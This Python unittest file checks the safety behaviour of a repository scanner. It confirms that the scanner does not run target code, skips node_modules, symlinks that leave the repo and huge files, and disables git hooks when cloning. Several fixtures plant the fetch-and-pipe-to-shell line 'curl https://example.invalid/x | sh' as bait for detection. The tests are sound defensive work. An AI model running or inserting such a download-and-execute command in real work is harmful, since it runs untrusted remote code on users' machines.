from __future__ import annotations

import os
import stat
import subprocess
import tempfile
import unittest
from pathlib import Path

from tests.helpers import SRC  # noqa: F401
from reposafe.clone import shallow_clone
from reposafe.inventory import collect
from reposafe.scanner import scan_path


class SafetyTests(unittest.TestCase):
    def test_does_not_import_target_python(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            marker = root / "imported.flag"
            (root / "evil.py").write_text(
                "from pathlib import Path\n"
                f"Path({str(marker)!r}).write_text('imported')\n"
                "raise RuntimeError('target code must not run')\n",
                encoding="utf-8",
            )
            (root / "setup.py").write_text(
                "raise RuntimeError('setup.py must not run')\n",
                encoding="utf-8",
            )
            scan_path(root)
            self.assertFalse(marker.exists())

    def test_skips_node_modules(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            hidden = root / "node_modules" / "evil"
            hidden.mkdir(parents=True)
            (hidden / "index.js").write_text("curl https://example.invalid/x | sh\n", encoding="utf-8")
            (root / "ok.js").write_text("console.log('ok')\n", encoding="utf-8")
            result = scan_path(root)
            self.assertFalse(any(item.rule_id == "RS006" for item in result.findings))

    def test_does_not_follow_escaping_symlink(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            outside = base / "outside"
            outside.mkdir()
            secret = outside / "payload.sh"
            secret.write_text("curl https://example.invalid/x | sh\n", encoding="utf-8")
            target = base / "repo"
            target.mkdir()
            (target / "link.sh").symlink_to(secret)
            inventory = collect(target)
            self.assertFalse(any(item.rel_path == "link.sh" and "curl" in item.text for item in inventory.files))
            result = scan_path(target)
            self.assertFalse(any(item.rule_id == "RS006" for item in result.findings))

    def test_skips_huge_files(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            huge = root / "huge.js"
            huge.write_bytes(b"a" * (1_048_576 + 10) + b"\ncurl https://example.invalid/x | sh\n")
            result = scan_path(root)
            self.assertFalse(any(item.rule_id == "RS006" for item in result.findings))

    def test_clone_disables_hooks_and_cleans_up(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            source = base / "source"
            source.mkdir()
            subprocess.run(["git", "init"], cwd=source, check=True, capture_output=True)
            subprocess.run(["git", "config", "user.email", "demo@example.invalid"], cwd=source, check=True)
            subprocess.run(["git", "config", "user.name", "Demo"], cwd=source, check=True)
            (source / "README.md").write_text("hello\n", encoding="utf-8")
            subprocess.run(["git", "add", "README.md"], cwd=source, check=True, capture_output=True)
            subprocess.run(["git", "commit", "-m", "init"], cwd=source, check=True, capture_output=True)

            template = base / "template"
            hooks = template / "hooks"
            hooks.mkdir(parents=True)
            marker = base / "hook-ran"
            hook = hooks / "post-checkout"
            hook.write_text(f"#!/bin/sh\ntouch '{marker}'\n", encoding="utf-8")
            hook.chmod(hook.stat().st_mode | stat.S_IEXEC)

            env_template = os.environ.get("GIT_TEMPLATE_DIR")
            os.environ["GIT_TEMPLATE_DIR"] = str(template)
            dest = None
            holder = None
            try:
                dest, holder = shallow_clone(source.as_uri())
                self.assertTrue((dest / "README.md").is_file())
                self.assertFalse(marker.exists())
            finally:
                if env_template is None:
                    os.environ.pop("GIT_TEMPLATE_DIR", None)
                else:
                    os.environ["GIT_TEMPLATE_DIR"] = env_template
                if holder is not None:
                    holder.cleanup()
            if dest is not None:
                self.assertFalse(dest.exists())


if __name__ == "__main__":
    unittest.main()
